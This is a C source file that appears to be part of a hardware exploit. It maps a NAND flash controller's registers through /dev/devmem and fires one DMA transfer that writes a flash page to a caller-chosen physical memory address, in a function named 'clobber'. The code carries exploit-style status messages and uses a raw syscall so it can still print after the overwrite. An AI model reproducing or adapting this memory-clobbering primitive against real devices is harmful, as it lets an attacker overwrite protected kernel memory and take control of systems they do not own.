#include <stdio.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <string.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/types.h>
#include <signal.h>
#include <stdint.h>
#include <unistd.h>
#include <syscall.h>

#include "nand.h"

static inline void nfc_writel(unsigned int val, volatile unsigned int *addr)
{
	*addr = val;
}

static inline unsigned int nfc_readl(volatile unsigned int *addr)
{
	return *addr;
}

static inline void nfc_writel_flush(unsigned int val, volatile void *addr)
{
	nfc_writel(val, (volatile unsigned int *)addr);
	(void)nfc_readl((volatile unsigned int *)addr);
}

static inline void nfc_write_indirect(volatile struct nfc_mem_regs *pm,
				      unsigned int addr, unsigned int val)
{
	nfc_writel(addr, &pm->cmd);
	nfc_writel(val, &pm->io);
}

static void raw_write(const char *s, int len)
{
	int ret;
	asm volatile(
		"movl %1, %%eax\n"
		"movl $1, %%ebx\n"
		"movl %2, %%ecx\n"
		"movl %3, %%edx\n"
		"int $0x80\n"
		"movl %%eax, %0\n"
		: "=r"(ret)
		: "i"(__NR_write), "r"(s), "r"(len)
		: "eax", "ebx", "ecx", "edx", "memory"
	);
}

int clobber_dma_ok;
int clobber_polls;
unsigned int clobber_irq;

int clobber(unsigned long addr, unsigned int pageno)
{
	int fd, mode;
	void *page;
	volatile struct nfc_mem_regs *mem_regs;
	volatile struct nfc_regs *regs;

	clobber_dma_ok = 0;
	clobber_polls = 0;
	clobber_irq = 0;

	fd = open("/dev/devmem", O_RDWR | O_SYNC);
	if (fd < 0) {
		printf("[-] Failed to open device file.\n");
		return -1;
	}

	page = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED,
			fd, NAND_MEM_REGS);
	if (page == MAP_FAILED) {
		printf("[-] Failed to map NAND mem regs: %s\n", strerror(errno));
		return -1;
	}
	mem_regs = (volatile struct nfc_mem_regs *)page;

	page = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED,
			fd, NAND_REGS);
	if (page == MAP_FAILED) {
		printf("[-] Failed to map NAND regs: %s\n", strerror(errno));
		return -1;
	}
	regs = (volatile struct nfc_regs *)page;

	printf("[D] NAND revision = 0x%08x\n", nfc_readl(&regs->revision));
	printf("[D] irq[0].en = 0x%04x, irq[0].sts = 0x%04x\n",
	       nfc_readl(&regs->irq[0].en), nfc_readl(&regs->irq[0].sts));
	printf("[D] DMA target phys = 0x%08lx, page = 0x%04x\n", addr, pageno);
	printf("[+] Firing ONE DMA (stale-only clear)...\n");
	fflush(stdout);

	/* === ONE DMA operation. No retries. === */

	unsigned int irq_en, irq_sts, stale_only;
	int dma_ok = 0;

	irq_en = nfc_readl(&regs->irq[0].en);
	irq_sts = nfc_readl(&regs->irq[0].sts);
	stale_only = irq_sts & ~irq_en;
	if (stale_only)
		nfc_writel_flush(stale_only, &regs->irq[0].sts);

	nfc_writel_flush(1, &regs->dma_en);

	mode = CMD_MODE_10 | (0 << 24);
	nfc_write_indirect(mem_regs, mode | pageno, 0x2000 | 1);
	nfc_write_indirect(mem_regs, mode | ((unsigned short)(addr >> 16) << 8), 0x2200);
	nfc_write_indirect(mem_regs, mode | ((unsigned short)addr << 8), 0x2300);
	nfc_write_indirect(mem_regs, mode | 0x14000, 0x2400);

	int polls = 0;
	while (polls < 500000) {
		irq_sts = nfc_readl(&regs->irq[0].sts);
		if (irq_sts & IRQ_STS_DMA_DONE) {
			dma_ok = 1;
			break;
		}
		polls++;
	}

	clobber_dma_ok = dma_ok;
	clobber_polls = polls;
	clobber_irq = irq_sts;

	nfc_writel_flush(IRQ_STS_DMA_DONE, &regs->irq[0].sts);
	nfc_writel_flush(0, &regs->dma_en);

	if (dma_ok) {
		raw_write("[D] DMA DONE\n", 13);
	} else {
		raw_write("[D] DMA TIMEOUT\n", 16);
	}

	return 0;
}
